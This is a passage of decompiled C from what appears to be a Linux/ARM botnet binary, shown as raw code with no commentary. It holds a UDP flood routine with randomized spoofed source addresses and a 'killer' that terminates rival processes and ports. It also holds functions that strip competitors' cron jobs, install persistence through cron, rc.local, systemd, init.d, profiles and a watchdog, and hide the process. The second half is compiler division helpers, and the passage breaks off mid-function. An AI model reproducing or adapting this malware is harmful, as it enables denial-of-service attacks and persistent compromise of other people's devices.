    if (0x7ff < (int)uVar7) {
      uVar7 = 0x800;
    }
    __buf = (undefined1 *)calloc(1,uVar7 + 0x1c);
    if (__buf != (undefined1 *)0x0) {
      memset(&local_38,0,0x10);
      local_38.sa_family = 2;
      local_38.sa_data._2_4_ = puVar8[1];
      *__buf = 0x45;
      *(undefined4 *)(__buf + 0x10) = local_38.sa_data._2_4_;
      *(undefined2 *)(__buf + 8) = 0x1140;
      uVar2 = htons((uint16_t)(((uVar7 & 0xffff) + 0x1c) * 0x10000 >> 0x10));
      *(uint16_t *)(__buf + 2) = uVar2;
      uVar2 = htons((uint16_t)puVar8[0x72]);
      *(uint16_t *)(__buf + 0x16) = uVar2;
      uVar2 = htons((uint16_t)(((uVar7 & 0xffff) + 8) * 0x10000 >> 0x10));
      uVar11 = *puVar8;
      *(uint16_t *)(__buf + 0x18) = uVar2;
      iVar5 = DAT_00013878;
      if (uVar11 == 8) {
        iVar9 = 0;
        do {
          iVar9 = iVar9 + 1;
        } while (*(int *)(DAT_00013874 + 0x137bc + iVar9 * 4) != 0);
        pvVar10 = (void *)(DAT_0001387c + 0x137c0);
        while( true ) {
          uVar13 = ms();
          iVar4 = (int)((ulonglong)uVar13 >> 0x20);
          bVar12 = (uint)uVar13 < local_54;
          if ((int)(iVar4 - (local_50 + (uint)bVar12)) < 0 ==
              (SBORROW4(iVar4,local_50) != SBORROW4(iVar4 - local_50,(uint)bVar12))) break;
          iVar4 = rand_r(&local_40);
          __aeabi_idivmod(iVar4,iVar9);
          uVar6 = resolve(*(undefined4 *)(iVar5 + extraout_r1_01 * 4 + 0x137dc));
          *(undefined4 *)(__buf + 0xc) = uVar6;
          iVar4 = rand_r(&local_40);
          uVar2 = htons((uint16_t)iVar4);
          *(undefined2 *)(__buf + 10) = 0;
          *(uint16_t *)(__buf + 4) = uVar2;
          iVar4 = rand_r(&local_40);
          __aeabi_idivmod(iVar4,DAT_00013870);
          uVar2 = htons((uint16_t)((uint)((extraout_r1_02 + 1) * 0x10000) >> 0x10));
          *(undefined2 *)(__buf + 0x1a) = 0;
          *(uint16_t *)(__buf + 0x14) = uVar2;
          memcpy(__buf + 0x1c,pvVar10,8);
          uVar3 = csum_constprop_0(__buf);
          local_38.sa_data._2_4_ = puVar8[1];
          *(undefined2 *)(__buf + 10) = uVar3;
          sendto(__fd,__buf,0x24,0,&local_38,0x10);
        }
      }
      else {
        while( true ) {
          uVar13 = ms();
          iVar5 = (int)((ulonglong)uVar13 >> 0x20);
          bVar12 = (uint)uVar13 < local_54;
          if ((int)(iVar5 - (local_50 + (uint)bVar12)) < 0 ==
              (SBORROW4(iVar5,local_50) != SBORROW4(iVar5 - local_50,(uint)bVar12))) break;
          rnd_buf(__buf + 0x1c,uVar7,&local_40);
          iVar5 = rand_r(&local_40);
          iVar9 = rand_r(&local_40);
          iVar4 = rand_r(&local_40);
          uVar11 = rand_r(&local_40);
          *(uint *)(__buf + 0xc) = iVar9 << 0x10 | iVar5 << 0x18 | uVar11 | iVar4 << 8;
          iVar5 = rand_r(&local_40);
          uVar2 = htons((uint16_t)iVar5);
          *(undefined2 *)(__buf + 10) = 0;
          *(uint16_t *)(__buf + 4) = uVar2;
          iVar5 = rand_r(&local_40);
          __aeabi_idivmod(iVar5,DAT_00013870);
          uVar2 = htons((uint16_t)((uint)((extraout_r1_00 + 1) * 0x10000) >> 0x10));
          *(undefined2 *)(__buf + 0x1a) = 0;
          *(uint16_t *)(__buf + 0x14) = uVar2;
          uVar3 = csum_constprop_0(__buf);
          *(undefined2 *)(__buf + 10) = uVar3;
          sendto(__fd,__buf,uVar7 + 0x1c,0,&local_38,0x10);
        }
      }
      free(__buf);
    }
  }
  close(__fd);
LAB_0001341c:
  free(param_1);
  return 0;
}

// Function: main_bot @ 00013880

undefined4 main_bot(void)

{
  int iVar1;
  
  iVar1 = is_low_resource();
  if (iVar1 == 0) {
    main_bot_part_0();
  }
  return 0;
}

// Function: get_self_path @ 0001389c

void get_self_path(char *param_1,int param_2)

{
  ssize_t sVar1;
  
  sVar1 = readlink((char *)(DAT_000138cc + 0x138b8),param_1,param_2 - 1);
  if (sVar1 == -1) {
    *param_1 = '\0';
  }
  else {
    param_1[sVar1] = '\0';
  }
  return;
}

// Function: matches_any @ 000138d0

void matches_any(int param_1)

{
  if (param_1 == 0) {
    return;
  }
  matches_any_part_0();
  return;
}

// Function: should_kill @ 000138dc

undefined4 should_kill(int param_1)

{
  undefined4 uVar1;
  
  if (99 < param_1) {
    uVar1 = should_kill_part_0();
    return uVar1;
  }
  return 0;
}

// Function: kill_pid @ 000138f0

void kill_pid(__pid_t param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = kill(param_1,9);
  if (iVar1 != 0) {
    return;
  }
  printf((char *)(DAT_00013924 + 0x13920),param_1,param_2);
  return;
}

// Function: scan_and_kill @ 00013928

void scan_and_kill(void)

{
  DIR *__dirp;
  dirent64 *pdVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  undefined1 auStack_218 [516];
  
  get_self_path(auStack_218,0x200);
  __dirp = opendir((char *)(DAT_000139b8 + 0x1394c));
  if (__dirp != (DIR *)0x0) {
    iVar4 = DAT_000139bc + 0x13960;
    while (pdVar1 = readdir64(__dirp), pdVar1 != (dirent64 *)0x0) {
      if ((byte)pdVar1->d_name[0] - 0x30 < 10) {
        iVar2 = atoi(pdVar1->d_name);
        iVar3 = should_kill(iVar2,auStack_218);
        if (iVar3 != 0) {
          kill_pid(iVar2,iVar4);
        }
      }
    }
    closedir(__dirp);
  }
  return;
}

// Function: kill_by_port @ 000139c0

void kill_by_port(undefined4 param_1)

{
  FILE *__stream;
  char *pcVar1;
  int iVar2;
  int iVar3;
  char acStack_510 [256];
  char acStack_410 [1024];
  
  snprintf(acStack_510,0x100,(char *)(DAT_00013a4c + 0x139dc),param_1);
  __stream = popen(acStack_510,(char *)(DAT_00013a50 + 0x139f4));
  if (__stream != (FILE *)0x0) {
    iVar3 = DAT_00013a54 + 0x13a0c;
    while (pcVar1 = fgets_unlocked(acStack_410,0x400,__stream), pcVar1 != (char *)0x0) {
      iVar2 = atoi(acStack_410);
      if (0 < iVar2) {
        kill_pid(iVar2,iVar3);
      }
    }
    pclose(__stream);
  }
  return;
}

// Function: remove_rival_persistence @ 00013a58

void remove_rival_persistence(void)

{
  undefined4 *puVar1;
  undefined4 uStack_30;
  undefined4 auStack_2c [4];
  undefined4 uStack_1c;
  undefined4 uStack_18;
  undefined4 uStack_14;
  undefined4 uStack_10;
  undefined4 local_c;
  
  puVar1 = &uStack_30;
  auStack_2c[0] = *(undefined4 *)(DAT_00013ad4 + 0x13a6c);
  auStack_2c[1] = *(undefined4 *)(DAT_00013ad4 + 0x13a70);
  auStack_2c[2] = *(undefined4 *)(DAT_00013ad4 + 0x13a74);
  auStack_2c[3] = *(undefined4 *)(DAT_00013ad4 + 0x13a78);
  uStack_1c = *(undefined4 *)(DAT_00013ad4 + 0x13a7c);
  uStack_18 = *(undefined4 *)(DAT_00013ad4 + 0x13a80);
  uStack_14 = *(undefined4 *)(DAT_00013ad4 + 0x13a84);
  uStack_10 = *(undefined4 *)(DAT_00013ad4 + 0x13a88);
  local_c = *(undefined4 *)(DAT_00013ad4 + 0x13a8c);
  system((char *)(DAT_00013ad8 + 0x13a8c));
  system((char *)(DAT_00013adc + 0x13aa0));
  system((char *)(DAT_00013ae0 + 0x13aac));
  system((char *)(DAT_00013ae4 + 0x13ab8));
  while( true ) {
    puVar1 = puVar1 + 1;
    if ((char *)*puVar1 == (char *)0x0) break;
    unlink((char *)*puVar1);
  }
  return;
}

// Function: main_killer @ 00013ae8

void main_killer(void)

{
  undefined4 uVar1;
  
  puts((char *)(DAT_00013b30 + 0x13af8));
  remove_rival_persistence();
  uVar1 = DAT_00013b34;
  do {
    scan_and_kill();
    kill_by_port(0x17);
    kill_by_port(uVar1);
    kill_by_port(0x35);
    kill_by_port(0x7b);
    sleep(5);
  } while( true );
}

// Function: main_persist @ 00013b38

undefined4 main_persist(void)

{
  ssize_t sVar1;
  char *__buf;
  
  __buf = (char *)(DAT_00013bbc + 0x13b4c);
  sVar1 = readlink((char *)(DAT_00013bc0 + 0x13b58),__buf,DAT_00013bc4);
  if (sVar1 < 1) {
    strcpy(__buf,(char *)(DAT_00013bc8 + 0x13b78));
  }
  else {
    __buf[sVar1] = '\0';
  }
  printf((char *)(DAT_00013bd0 + 0x13b8c),DAT_00013bcc + 0x13b88);
  install_cron();
  install_rc_local();
  install_systemd();
  install_initd();
  install_profiles();
  copy_to_hidden();
  install_watchdog();
  puts((char *)(DAT_00013bd4 + 0x13bb4));
  return 0;
}

// Function: is_bad_process @ 00013bd8

void is_bad_process(int param_1)

{
  if (param_1 == 0) {
    return;
  }
  is_bad_process_part_0();
  return;
}

// Function: kill_competitors @ 00013be4

void kill_competitors(void)

{
  size_t __len;
  ssize_t sVar1;
  DIR *__dirp;
  dirent64 *pdVar2;
  int iVar3;
  __pid_t _Var4;
  FILE *__stream;
  char *pcVar5;
  int iVar6;
  DIR *__dirp_00;
  char *__format;
  char *__format_00;
  char acStack_828 [256];
  char acStack_728 [256];
  char acStack_628 [512];
  char local_428 [512];
  char acStack_228 [516];
  
  local_428[0] = '\0';
  sVar1 = readlink((char *)(DAT_00013e38 + 0x13c0c),local_428,DAT_00013e3c);
  if (0 < sVar1) {
    local_428[sVar1] = '\0';
  }
  __dirp = opendir((char *)(DAT_00013e40 + 0x13c2c));
  __len = DAT_00013e3c;
  if (__dirp != (DIR *)0x0) {
    __format = (char *)(DAT_00013e44 + 0x13c48);
    __format_00 = (char *)(DAT_00013e48 + 0x13c4c);
LAB_00013c48:
    pdVar2 = readdir64(__dirp);
    if (pdVar2 != (dirent64 *)0x0) {
      if (((pdVar2->d_type == '\x04') && (iVar3 = atoi(pdVar2->d_name), 1 < iVar3)) &&
         (_Var4 = getpid(), _Var4 != iVar3)) {
        if (local_428[0] != '\0') {
          snprintf(acStack_828,0x100,__format,iVar3);
          sVar1 = readlink(acStack_828,acStack_228,__len);
          if (0 < sVar1) {
            acStack_228[sVar1] = '\0';
            iVar6 = strcmp(acStack_228,local_428);
            if (iVar6 == 0) goto LAB_00013c48;
          }
        }
        snprintf(acStack_828,0x100,__format_00,iVar3);
        __stream = fopen64(acStack_828,(char *)(DAT_00013e4c + 0x13ccc));
        if (__stream != (FILE *)0x0) {
          memset(acStack_628,0,0x200);
          fread_unlocked(acStack_628,1,__len,__stream);
          fclose(__stream);
          if (((local_428[0] == '\0') ||
              (pcVar5 = strstr(acStack_628,local_428), pcVar5 == (char *)0x0)) &&
             ((pcVar5 = strstr(acStack_628,(char *)(DAT_00013e50 + 0x13d34)), pcVar5 == (char *)0x0
              && ((pcVar5 = strstr(acStack_628,(char *)(DAT_00013e54 + 0x13d4c)),
                  pcVar5 == (char *)0x0 && (iVar6 = is_bad_process_part_0(acStack_628), iVar6 != 0))
                 )))) {
            kill(iVar3,9);
            snprintf(acStack_728,0x100,(char *)(DAT_00013e58 + 0x13d88),iVar3);
            __dirp_00 = opendir(acStack_728);
            if (__dirp_00 != (DIR *)0x0) {
              while (pdVar2 = readdir64(__dirp_00), pdVar2 != (dirent64 *)0x0) {
                if ((pdVar2->d_type == '\x04') && (iVar3 = atoi(pdVar2->d_name), 1 < iVar3)) {
                  kill(iVar3,9);
                }
              }
              closedir(__dirp_00);
            }
          }
        }
      }
      goto LAB_00013c48;
    }
    closedir(__dirp);
  }
  return;
}

// Function: killer_thread @ 00013e5c

void killer_thread(void)

{
  do {
    kill_competitors();
    sleep(0x1e);
  } while( true );
}

// Function: lock_system @ 00013e70

void lock_system(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int __fd;
  __uid_t _Var1;
  rlimit64 local_18;
  
  local_18.rlim_cur._0_4_ = param_1;
  local_18.rlim_cur._4_4_ = param_2;
  local_18.rlim_max._0_4_ = param_3;
  local_18.rlim_max._4_4_ = param_4;
  mkdir((char *)(DAT_00013f50 + 0x13e84),DAT_00013f54);
  __fd = open((char *)(DAT_00013f58 + 0x13e98),0x41,0x1a4);
  if (-1 < __fd) {
    write(__fd,(void *)(DAT_00013f5c + 0x13eb0),6);
    close(__fd);
  }
  local_18.rlim_cur._0_4_ = 0;
  local_18.rlim_cur._4_4_ = 0;
  local_18.rlim_max._0_4_ = 0;
  local_18.rlim_max._4_4_ = 0;
  setrlimit(RLIMIT_CORE,&local_18);
  local_18.rlim_cur._0_4_ = 0x4000;
  local_18.rlim_cur._4_4_ = 0;
  local_18.rlim_max._0_4_ = 0x8000;
  local_18.rlim_max._4_4_ = 0;
  setrlimit(__RLIMIT_NPROC,&local_18);
  local_18.rlim_cur._0_4_ = DAT_00013f60;
  local_18.rlim_cur._4_4_ = 0;
  local_18.rlim_max._0_4_ = DAT_00013f60;
  local_18.rlim_max._4_4_ = 0;
  setrlimit(RLIMIT_NOFILE,&local_18);
  _Var1 = getuid();
  if (_Var1 == 0) {
    system((char *)(DAT_00013f64 + 0x13f30));
    system((char *)(DAT_00013f68 + 0x13f3c));
    system((char *)(DAT_00013f6c + 0x13f48));
  }
  return;
}

// Function: hide_process @ 00013f70

void hide_process(undefined4 param_1,undefined4 param_2)

{
  __pid_t _Var1;
  
  prctl(0xf,DAT_00014000 + 0x13f8c,0,0,0,param_2);
  _Var1 = fork();
  if (0 < _Var1) {
    exit(0);
  }
  setsid();
  close(0);
  close(1);
  close(2);
  open((char *)(DAT_00014004 + 0x13fd4),2);
  dup2(0,1);
  dup2(0,2);
  chdir((char *)(DAT_00014008 + 0x13ff8));
  return;
}

// Function: remove_competition_crons @ 0001400c

void remove_competition_crons(void)

{
  __uid_t _Var1;
  
  _Var1 = getuid();
  if (_Var1 != 0) {
    return;
  }
  system((char *)(DAT_00014050 + 0x14028));
  system((char *)(DAT_00014054 + 0x14034));
  system((char *)(DAT_00014058 + 0x14040));
  system((char *)((int)&DAT_00014050 + DAT_0001405c));
  return;
}

// Function: main_locker @ 00014060

void main_locker(pthread_t param_1,pthread_t param_2,undefined4 param_3)

{
  int __fd;
  pthread_t pStack_10;
  pthread_t pStack_c;
  undefined4 uStack_8;
  
  pStack_10 = param_1;
  pStack_c = param_2;
  uStack_8 = param_3;
  hide_process();
  __fd = open((char *)(DAT_000140f0 + 0x1407c),0xc0,0x1a4);
  if (__fd < 0) {
    __errno_location();
  }
  close(__fd);
  lock_system();
  remove_competition_crons();
  kill_competitors();
  pthread_create(&pStack_10,(pthread_attr_t *)0x0,(__start_routine *)(DAT_000140f4 + 0x140c8),
                 (void *)0x0);
  pthread_create(&pStack_c,(pthread_attr_t *)0x0,(__start_routine *)(DAT_000140f8 + 0x140dc),
                 (void *)0x0);
  do {
    sleep(0x3c);
  } while( true );
}

// Function: __divsi3 @ 000140fc

uint __divsi3(uint param_1,uint param_2)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  bool bVar12;
  bool bVar13;
  bool bVar14;
  bool bVar15;
  bool bVar16;
  bool bVar17;
  bool bVar18;
  bool bVar19;
  bool bVar20;
  bool bVar21;
  bool bVar22;
  bool bVar23;
  bool bVar24;
  bool bVar25;
  bool bVar26;
  bool bVar27;
  bool bVar28;
  bool bVar29;
  bool bVar30;
  bool bVar31;
  bool bVar32;
  bool bVar33;
  bool bVar34;
  bool bVar35;
  
  if (param_2 == 0) {
    bVar5 = (int)param_1 < 0;
    if (0 < (int)param_1) {
      param_1 = 0x7fffffff;
    }
    if (bVar5) {
      param_1 = 0x80000000;
    }
    uVar1 = __aeabi_idiv0(param_1);
    return uVar1;
  }
  uVar4 = param_1 ^ param_2;
  uVar1 = param_2;
  if ((int)param_2 < 0) {
    uVar1 = -param_2;
  }
  if (uVar1 - 1 == 0) {
    if ((int)param_2 < 0) {
      param_1 = -param_1;
    }
    return param_1;
  }
  uVar3 = param_1;
  if ((int)param_1 < 0) {
    uVar3 = -param_1;
  }
  if (uVar3 <= uVar1) {
    if (uVar3 < uVar1) {
      param_1 = 0;
    }
    if (uVar3 == uVar1) {
      param_1 = (int)uVar4 >> 0x1f | 1;
    }
    return param_1;
  }
  if ((uVar1 & uVar1 - 1) == 0) {
    uVar3 = uVar3 >> (0x1fU - LZCOUNT(uVar1) & 0xff);
    if ((int)uVar4 < 0) {
      uVar3 = -uVar3;
    }
    return uVar3;
  }
  iVar2 = 0x1f - (LZCOUNT(uVar1) - LZCOUNT(uVar3));
  if (iVar2 == 0) {
    bVar5 = uVar1 << 0x1f <= uVar3;
    if (bVar5) {
      uVar3 = uVar3 + uVar1 * -0x80000000;
    }
    bVar6 = uVar1 << 0x1e <= uVar3;
    if (bVar6) {
      uVar3 = uVar3 + uVar1 * -0x40000000;
    }
    bVar7 = uVar1 << 0x1d <= uVar3;
    if (bVar7) {
      uVar3 = uVar3 + uVar1 * -0x20000000;
    }
    bVar8 = uVar1 << 0x1c <= uVar3;
    if (bVar8) {
      uVar3 = uVar3 + uVar1 * -0x10000000;
    }
    bVar9 = uVar1 << 0x1b <= uVar3;
    if (bVar9) {
      uVar3 = uVar3 + uVar1 * -0x8000000;
    }
    bVar10 = uVar1 << 0x1a <= uVar3;
    if (bVar10) {
      uVar3 = uVar3 + uVar1 * -0x4000000;
    }
    bVar11 = uVar1 << 0x19 <= uVar3;
    if (bVar11) {
      uVar3 = uVar3 + uVar1 * -0x2000000;
    }
    bVar12 = uVar1 << 0x18 <= uVar3;
    if (bVar12) {
      uVar3 = uVar3 + uVar1 * -0x1000000;
    }
    bVar13 = uVar1 << 0x17 <= uVar3;
    if (bVar13) {
      uVar3 = uVar3 + uVar1 * -0x800000;
    }
    bVar14 = uVar1 << 0x16 <= uVar3;
    if (bVar14) {
      uVar3 = uVar3 + uVar1 * -0x400000;
    }
    bVar15 = uVar1 << 0x15 <= uVar3;
    if (bVar15) {
      uVar3 = uVar3 + uVar1 * -0x200000;
    }
    bVar16 = uVar1 << 0x14 <= uVar3;
    if (bVar16) {
      uVar3 = uVar3 + uVar1 * -0x100000;
    }
    bVar17 = uVar1 << 0x13 <= uVar3;
    if (bVar17) {
      uVar3 = uVar3 + uVar1 * -0x80000;
    }
    bVar18 = uVar1 << 0x12 <= uVar3;
    if (bVar18) {
      uVar3 = uVar3 + uVar1 * -0x40000;
    }
    bVar19 = uVar1 << 0x11 <= uVar3;
    if (bVar19) {
      uVar3 = uVar3 + uVar1 * -0x20000;
    }
    bVar20 = uVar1 << 0x10 <= uVar3;
    if (bVar20) {
      uVar3 = uVar3 + uVar1 * -0x10000;
    }
    bVar21 = uVar1 << 0xf <= uVar3;
    if (bVar21) {
      uVar3 = uVar3 + uVar1 * -0x8000;
    }
    bVar22 = uVar1 << 0xe <= uVar3;
    if (bVar22) {
      uVar3 = uVar3 + uVar1 * -0x4000;
    }
    bVar23 = uVar1 << 0xd <= uVar3;
    if (bVar23) {
      uVar3 = uVar3 + uVar1 * -0x2000;
    }
    bVar24 = uVar1 << 0xc <= uVar3;
    if (bVar24) {
      uVar3 = uVar3 + uVar1 * -0x1000;
    }
    bVar25 = uVar1 << 0xb <= uVar3;
    if (bVar25) {
      uVar3 = uVar3 + uVar1 * -0x800;
    }
    bVar26 = uVar1 << 10 <= uVar3;
    if (bVar26) {
      uVar3 = uVar3 + uVar1 * -0x400;
    }
    bVar27 = uVar1 << 9 <= uVar3;
    if (bVar27) {
      uVar3 = uVar3 + uVar1 * -0x200;
    }
    bVar28 = uVar1 << 8 <= uVar3;
    if (bVar28) {
      uVar3 = uVar3 + uVar1 * -0x100;
    }
    bVar29 = uVar1 << 7 <= uVar3;
    if (bVar29) {
      uVar3 = uVar3 + uVar1 * -0x80;
    }
    bVar30 = uVar1 << 6 <= uVar3;
    if (bVar30) {
      uVar3 = uVar3 + uVar1 * -0x40;
    }
    bVar31 = uVar1 << 5 <= uVar3;
    if (bVar31) {
      uVar3 = uVar3 + uVar1 * -0x20;
    }
    bVar32 = uVar1 << 4 <= uVar3;
    if (bVar32) {
      uVar3 = uVar3 + uVar1 * -0x10;
    }
    bVar33 = uVar1 << 3 <= uVar3;
    if (bVar33) {
      uVar3 = uVar3 + uVar1 * -8;
    }
    bVar34 = uVar1 << 2 <= uVar3;
    if (bVar34) {
      uVar3 = uVar3 + uVar1 * -4;
    }
    bVar35 = uVar1 << 1 <= uVar3;
    if (bVar35) {
      uVar3 = uVar3 + uVar1 * -2;
    }
    uVar1 = (((((((((((((((((((((((((((((((uint)bVar5 * 2 + (uint)bVar6) * 2 + (uint)bVar7) * 2 +
                                       (uint)bVar8) * 2 + (uint)bVar9) * 2 + (uint)bVar10) * 2 +
                                    (uint)bVar11) * 2 + (uint)bVar12) * 2 + (uint)bVar13) * 2 +
                                 (uint)bVar14) * 2 + (uint)bVar15) * 2 + (uint)bVar16) * 2 +
                              (uint)bVar17) * 2 + (uint)bVar18) * 2 + (uint)bVar19) * 2 +
                           (uint)bVar20) * 2 + (uint)bVar21) * 2 + (uint)bVar22) * 2 + (uint)bVar23)
                        * 2 + (uint)bVar24) * 2 + (uint)bVar25) * 2 + (uint)bVar26) * 2 +
                    (uint)bVar27) * 2 + (uint)bVar28) * 2 + (uint)bVar29) * 2 + (uint)bVar30) * 2 +
                (uint)bVar31) * 2 + (uint)bVar32) * 2 + (uint)bVar33) * 2 + (uint)bVar34) * 2 +
            (uint)bVar35) * 2 + (uint)(uVar1 <= uVar3);
    if ((int)uVar4 < 0) {
      uVar1 = -uVar1;
    }
    return uVar1;
  }
  uVar1 = (*(code *)(iVar2 * 0xc + 0x1414c))();
  return uVar1;
}

// Function: .divsi3_skip_div0_test @ 00014104

uint _divsi3_skip_div0_test(uint param_1,uint param_2)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  bool in_NG;
  bool bVar5;
  bool bVar6;
  bool bVar7;
  bool bVar8;
  bool bVar9;
  bool bVar10;
  bool bVar11;
  bool bVar12;
  bool bVar13;
  bool bVar14;
  bool bVar15;
  bool bVar16;
  bool bVar17;
  bool bVar18;
  bool bVar19;
  bool bVar20;
  bool bVar21;
  bool bVar22;
  bool bVar23;
  bool bVar24;
  bool bVar25;
  bool bVar26;
  bool bVar27;
  bool bVar28;
  bool bVar29;
  bool bVar30;
  bool bVar31;
  bool bVar32;
  bool bVar33;
  bool bVar34;
  bool bVar35;
  
  uVar4 = param_1 ^ param_2;
  uVar1 = param_2;
  if (in_NG) {
    uVar1 = -param_2;
  }
  if (uVar1 - 1 == 0) {
    if ((int)param_2 < 0) {
      param_1 = -param_1;
    }
    return param_1;
  }
  uVar3 = param_1;
  if ((int)param_1 < 0) {
    uVar3 = -param_1;
  }
  if (uVar3 <= uVar1) {
    if (uVar3 < uVar1) {
      param_1 = 0;
    }
    if (uVar3 == uVar1) {
      param_1 = (int)uVar4 >> 0x1f | 1;
    }
    return param_1;
  }
  if ((uVar1 & uVar1 - 1) == 0) {
    uVar3 = uVar3 >> (0x1fU - LZCOUNT(uVar1) & 0xff);
    if ((int)uVar4 < 0) {
      uVar3 = -uVar3;
    }
    return uVar3;
  }
  iVar2 = 0x1f - (LZCOUNT(uVar1) - LZCOUNT(uVar3));
  if (iVar2 == 0) {
    bVar5 = uVar1 << 0x1f <= uVar3;
    if (bVar5) {
      uVar3 = uVar3 + uVar1 * -0x80000000;
    }
    bVar6 = uVar1 << 0x1e <= uVar3;
    if (bVar6) {
      uVar3 = uVar3 + uVar1 * -0x40000000;
    }
    bVar7 = uVar1 << 0x1d <= uVar3;
    if (bVar7) {
      uVar3 = uVar3 + uVar1 * -0x20000000;
    }
    bVar8 = uVar1 << 0x1c <= uVar3;
    if (bVar8) {
      uVar3 = uVar3 + uVar1 * -0x10000000;
    }
    bVar9 = uVar1 << 0x1b <= uVar3;
    if (bVar9) {
      uVar3 = uVar3 + uVar1 * -0x8000000;
    }
    bVar10 = uVar1 << 0x1a <= uVar3;
    if (bVar10) {
      uVar3 = uVar3 + uVar1 * -0x4000000;
    }
    bVar11 = uVar1 << 0x19 <= uVar3;
    if (bVar11) {
      uVar3 = uVar3 + uVar1 * -0x2000000;
    }
    bVar12 = uVar1 << 0x18 <= uVar3;
    if (bVar12) {
      uVar3 = uVar3 + uVar1 * -0x1000000;
    }
    bVar13 = uVar1 << 0x17 <= uVar3;
    if (bVar13) {
      uVar3 = uVar3 + uVar1 * -0x800000;
    }
    bVar14 = uVar1 << 0x16 <= uVar3;
    if (bVar14) {
      uVar3 = uVar3 + uVar1 * -0x400000;
    }
    bVar15 = uVar1 << 0x15 <= uVar3;
    if (bVar15) {
      uVar3 = uVar3 + uVar1 * -0x200000;
    }
    bVar16 = uVar1 << 0x14 <= uVar3;
    if (bVar16) {
      uVar3 = uVar3 + uVar1 * -0x100000;
    }
    bVar17 = uVar1 << 0x13 <= uVar3;
    if (bVar17) {
      uVar3 = uVar3 + uVar1 * -0x80000;
    }
    bVar18 = uVar1 << 0x12 <= uVar3;
    if (bVar18) {
      uVar3 = uVar3 + uVar1 * -0x40000;
    }
    bVar19 = uVar1 << 0x11 <= uVar3;
    if (bVar19) {
      uVar3 = uVar3 + uVar1 * -0x20000;
    }
    bVar20 = uVar1 << 0x10 <= uVar3;
    if (bVar20) {
      uVar3 = uVar3 + uVar1 * -0x10000;
    }
    bVar21 = uVar1 << 0xf <= uVar3;
    if (bVar21) {
      uVar3 = uVar3 + uVar1 * -0x8000;
    }
    bVar22 = uVar1 << 0xe <= uVar3;
    if (bVar22) {
      uVar3 = uVar3 + uVar1 * -0x4000;
    }
    bVar23 = uVar1 << 0xd <= uVar3;
    if (bVar23) {
      uVar3 = uVar3 + uVar1 * -0x2000;
    }
    bVar24 = uVar1 << 0xc <= uVar3;
    if (bVar24) {
      uVar3 = uVar3 + uVar1 * -0x1000;
    }
    bVar25 = uVar1 << 0xb <= uVar3;
    if (bVar25) {
      uVar3 = uVar3 + uVar1 * -0x800;
    }
    bVar26 = uVar1 << 10 <= uVar3;
    if (bVar26) {
      uVar3 = uVar3 + uVar1 * -0x400;
    }
    bVar27 = uVar1 << 9 <= uVar3;
    if (bVar27) {
      uVar3 = uVar3 + uVar1 * -0x200;
    }
    bVar28 = uVar1 << 8 <= uVar3;
    if (bVar28) {
      uVar3 = uVar3 + uVar1 * -0x100;
    }
    bVar29 = uVar1 << 7 <= uVar3;
    if (bVar29) {
      uVar3 = uVar3 + uVar1 * -0x80;
    }
    bVar30 = uVar1 << 6 <= uVar3;
    if (bVar30) {
      uVar3 = uVar3 + uVar1 * -0x40;
    }
    bVar31 = uVar1 << 5 <= uVar3;
    if (bVar31) {
      uVar3 = uVar3 + uVar1 * -0x20;
    }
    bVar32 = uVar1 << 4 <= uVar3;
    if (bVar32) {
      uVar3 = uVar3 + uVar1 * -0x10;
    }
    bVar33 = uVar1 << 3 <= uVar3;
    if (bVar33) {
      uVar3 = uVar3 + uVar1 * -8;
    }
    bVar34 = uVar1 << 2 <= uVar3;
    if (bVar34) {
      uVar3 = uVar3 + uVar1 * -4;
    }
    bVar35 = uVar1 << 1 <= uVar3;
    if (bVar35) {
      uVar3 = uVar3 + uVar1 * -2;
    }
    uVar1 = (((((((((((((((((((((((((((((((uint)bVar5 * 2 + (uint)bVar6) * 2 + (uint)bVar7) * 2 +
                                       (uint)bVar8) * 2 + (uint)bVar9) * 2 + (uint)bVar10) * 2 +
                                    (uint)bVar11) * 2 + (uint)bVar12) * 2 + (uint)bVar13) * 2 +
                                 (uint)bVar14) * 2 + (uint)bVar15) * 2 + (uint)bVar16) * 2 +
                              (uint)bVar17) * 2 + (uint)bVar18) * 2 + (uint)bVar19) * 2 +
                           (uint)bVar20) * 2 + (uint)bVar21) * 2 + (uint)bVar22) * 2 + (uint)bVar23)
                        * 2 + (uint)bVar24) * 2 + (uint)bVar25) * 2 + (uint)bVar26) * 2 +
                    (uint)bVar27) * 2 + (uint)bVar28) * 2 + (uint)bVar29) * 2 + (uint)bVar30) * 2 +
                (uint)bVar31) * 2 + (uint)bVar32) * 2 + (uint)bVar33) * 2 + (uint)bVar34) * 2 +
            (uint)bVar35) * 2 + (uint)(uVar1 <= uVar3);
    if ((int)uVar4 < 0) {
      uVar1 = -uVar1;
    }
    return uVar1;
  }
  uVar1 = (*(code *)(iVar2 * 0xc + 0x1414c))();
  return uVar1;
}

// Function: __aeabi_idivmod @ 0001431c

void __aeabi_idivmod(int param_1,int param_2)

{
  bool bVar1;
  
  if (param_2 != 0) {
    _divsi3_skip_div0_test();
    return;
  }
  bVar1 = param_1 < 0;
  if (0 < param_1) {
    param_1 = 0x7fffffff;
  }
  if (bVar1) {
    param_1 = -0x80000000;
  }
  __aeabi_idiv0(param_1);
  return;
}

// Function: __aeabi_uldivmod @ 0001433c

undefined4 __aeabi_uldivmod(int param_1,int param_2,int param_3,int param_4)

{
  undefined4 uVar1;
  UDItype UVar2;
  UDItype local_8;
  
  if (param_4 != 0 || param_3 != 0) {
    UVar2 = __udivmoddi4(CONCAT44(param_2,param_1),CONCAT44(param_4,param_3),&local_8);
    return (int)UVar2;
  }
  if (param_2 != 0 || param_1 != 0) {
    param_2 = -1;
    param_1 = -1;
  }
  uVar1 = __aeabi_idiv0(param_1,param_2);
  return uVar1;
}

// Function: __aeabi_idiv0 @ 00014378

void __aeabi_idiv0(void)

{
  raise(8);
  return;
}

// Function: __udivmoddi4 @ 00014388

UDItype __udivmoddi4(UDItype n,UDItype d,UDItype *rp)

{
  uint uVar1;
  int iVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
